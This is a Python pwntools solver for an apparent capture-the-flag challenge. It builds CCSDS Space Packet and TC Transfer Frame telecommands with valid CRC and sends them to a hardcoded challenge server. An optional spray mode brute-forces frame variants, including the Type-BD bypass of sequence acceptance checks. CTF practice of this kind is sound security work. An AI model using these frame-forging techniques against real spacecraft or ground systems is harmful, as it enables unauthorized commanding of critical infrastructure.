#!/usr/bin/env python3
from pwn import *
import argparse
import itertools
import sys

HOST = "154.57.164.65"
PORT = 31351

SCID = 12
VCID = 3
APID = 42
USER_PAYLOAD = b"GIVE-ME-THE-FLAG"


# ============================================================
# CCSDS Space Packet
# Primary header: 6 bytes
#
# Packet ID:
#   version: 3 bits
#   type: 1 bit
#   secondary header flag: 1 bit
#   APID: 11 bits
#
# Packet Sequence Control:
#   sequence flags: 2 bits
#   sequence count: 14 bits
#
# Packet Length:
#   length of packet data field - 1
# ============================================================

def generate_space_packet(
    apid: int,
    packet_count: int,
    payload: bytes,
    packet_type: int = 1,
    secondary_header_flag: int = 0,
    sequence_flags: int = 0b11,
) -> bytes:
    assert 0 <= apid <= 0x7FF
    assert 0 <= packet_count <= 0x3FFF
    assert packet_type in (0, 1)
    assert secondary_header_flag in (0, 1)
    assert 0 <= sequence_flags <= 0b11
    assert len(payload) > 0

    version = 0

    packet_id = (
        (version << 13)
        | (packet_type << 12)
        | (secondary_header_flag << 11)
        | apid
    )

    packet_sequence_control = (
        (sequence_flags << 14)
        | packet_count
    )

    packet_data_length = len(payload) - 1

    packet = (
        packet_id.to_bytes(2, "big")
        + packet_sequence_control.to_bytes(2, "big")
        + packet_data_length.to_bytes(2, "big")
        + payload
    )

    return packet


# ============================================================
# CCSDS TC FECF / CRC
#
# Spec section 4.1.4:
#   G(x) = x^16 + x^12 + x^5 + 1
#
# This is CRC-16-CCITT style:
#   poly    = 0x1021
#   init    = 0xffff
#   refin   = false
#   refout  = false
#   xorout  = 0x0000
# ============================================================

def ccsds_fecf(data: bytes) -> int:
    crc = 0xFFFF
    poly = 0x1021

    for b in data:
        crc ^= b << 8
        for _ in range(8):
            if crc & 0x8000:
                crc = ((crc << 1) ^ poly) & 0xFFFF
            else:
                crc = (crc << 1) & 0xFFFF

    return crc


def append_fecf(frame_without_fecf: bytes) -> bytes:
    fecf = ccsds_fecf(frame_without_fecf)
    return frame_without_fecf + fecf.to_bytes(2, "big")


def verify_fecf(full_frame: bytes) -> bool:
    return ccsds_fecf(full_frame) == 0


# ============================================================
# CCSDS TC Transfer Frame
#
# Primary header: 5 bytes
#
# Bits:
#   version number: 2 bits, must be 00
#   bypass flag: 1 bit
#   control command flag: 1 bit
#   reserved spare: 2 bits, must be 00
#   spacecraft id: 10 bits
#   virtual channel id: 6 bits
#   frame length: 10 bits
#   frame sequence number: 8 bits
#
# Frame length = total octets in full frame - 1
# Full frame = 5-byte header + data field + 2-byte FECF
# ============================================================

def generate_tc_frame(
    spacecraft_id: int,
    virtual_channel_id: int,
    tc_packet_count: int,
    payload: bytes,
    bypass_flag: int = 0,
    control_command_flag: int = 0,
    use_segment_header: bool = False,
    map_id: int = 0,
) -> bytes:
    assert 0 <= spacecraft_id <= 0x3FF
    assert 0 <= virtual_channel_id <= 0x3F
    assert 0 <= tc_packet_count <= 0xFF
    assert bypass_flag in (0, 1)
    assert control_command_flag in (0, 1)
    assert 0 <= map_id <= 0x3F

    version = 0
    reserved_spare = 0

    data_field = payload

    if use_segment_header:
        # Segment header:
        # sequence flags = 0b11 means no segmentation
        # MAP ID = map_id
        segment_header = ((0b11 << 6) | map_id).to_bytes(1, "big")
        data_field = segment_header + payload

    total_frame_len = 5 + len(data_field) + 2
    frame_length_field = total_frame_len - 1

    assert frame_length_field <= 0x3FF

    first_16 = (
        (version << 14)
        | (bypass_flag << 13)
        | (control_command_flag << 12)
        | (reserved_spare << 10)
        | spacecraft_id
    )

    second_16 = (
        (virtual_channel_id << 10)
        | frame_length_field
    )

    header = (
        first_16.to_bytes(2, "big")
        + second_16.to_bytes(2, "big")
        + tc_packet_count.to_bytes(1, "big")
    )

    frame_without_fecf = header + data_field
    full_frame = append_fecf(frame_without_fecf)

    assert verify_fecf(full_frame), "Internal CRC/FECF verification failed"

    return full_frame


def send_frame(host: str, port: int, frame: bytes, hexline: bool = False, timeout: float = 3.0) -> bytes:
    r = remote(host, port, timeout=timeout)

    if hexline:
        r.sendline(frame.hex().encode())
    else:
        r.send(frame)

    try:
        response = r.recvrepeat(timeout=timeout)
    except EOFError:
        response = b""

    r.close()
    return response


def dump_candidate(name: str, frame: bytes):
    log.info(f"{name}")
    log.info(f"frame length: {len(frame)} bytes")
    log.info(f"frame hex: {frame.hex()}")
    log.info(f"fecf: {frame[-2:].hex()}")
    log.info(f"crc check over full frame: {ccsds_fecf(frame):04x}")


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--host", default=HOST)
    parser.add_argument("--port", type=int, default=PORT)
    parser.add_argument("--hexline", action="store_true", help="Send hex string instead of raw bytes")
    parser.add_argument("--spray", action="store_true", help="Try common CCSDS challenge variants")
    parser.add_argument("--timeout", type=float, default=3.0)
    args = parser.parse_args()

    context.log_level = "info"

    if not args.spray:
        # Most likely correct interpretation:
        # - Space Packet APID 42 contains GIVE-ME-THE-FLAG
        # - TC frame SCID 12, VCID 3
        # - Type-AD frame: bypass=0, control=0
        # - No segment header, because the challenge only mentions APID/VCID
        space_packet = generate_space_packet(
            apid=APID,
            packet_count=0,
            payload=USER_PAYLOAD,
            packet_type=1,
        )

        frame = generate_tc_frame(
            spacecraft_id=SCID,
            virtual_channel_id=VCID,
            tc_packet_count=0,
            payload=space_packet,
            bypass_flag=0,
            control_command_flag=0,
            use_segment_header=False,
        )

        dump_candidate("single proper CCSDS candidate", frame)

        response = send_frame(
            args.host,
            args.port,
            frame,
            hexline=args.hexline,
            timeout=args.timeout,
        )

        print("\n========== SERVER RESPONSE ==========")
        print(response.decode(errors="replace"))
        print("=====================================")
        return

    # Spray mode tries a few realistic variants:
    # packet_type=1: telecommand/application command packet
    # packet_type=0: some CTF parsers ignore packet type or expect 0
    # bypass=0: Type-AD
    # bypass=1: Type-BD, bypasses FARM sequence acceptance checks
    # segment header absent/present: some implementations configure a MAP header
    candidates = []

    for packet_type, bypass_flag, use_segment_header in itertools.product(
        [1, 0],
        [0, 1],
        [False, True],
    ):
        space_packet = generate_space_packet(
            apid=APID,
            packet_count=0,
            payload=USER_PAYLOAD,
            packet_type=packet_type,
        )

        frame = generate_tc_frame(
            spacecraft_id=SCID,
            virtual_channel_id=VCID,
            tc_packet_count=0,
            payload=space_packet,
            bypass_flag=bypass_flag,
            control_command_flag=0,
            use_segment_header=use_segment_header,
            map_id=0,
        )

        name = (
            f"packet_type={packet_type}, "
            f"bypass={bypass_flag}, "
            f"segment_header={use_segment_header}"
        )

        candidates.append((name, frame))

    for name, frame in candidates:
        print("\n" + "=" * 80)
        dump_candidate(name, frame)

        response = send_frame(
            args.host,
            args.port,
            frame,
            hexline=args.hexline,
            timeout=args.timeout,
        )

        print("response repr:", repr(response))
        print("response text:", response.decode(errors="replace"))

        low = response.lower()
        if b"flag" in low or b"{" in response or b"ctf" in low:
            print("\n[+] Interesting response found, stopping.")
            break


if __name__ == "__main__":
    main()
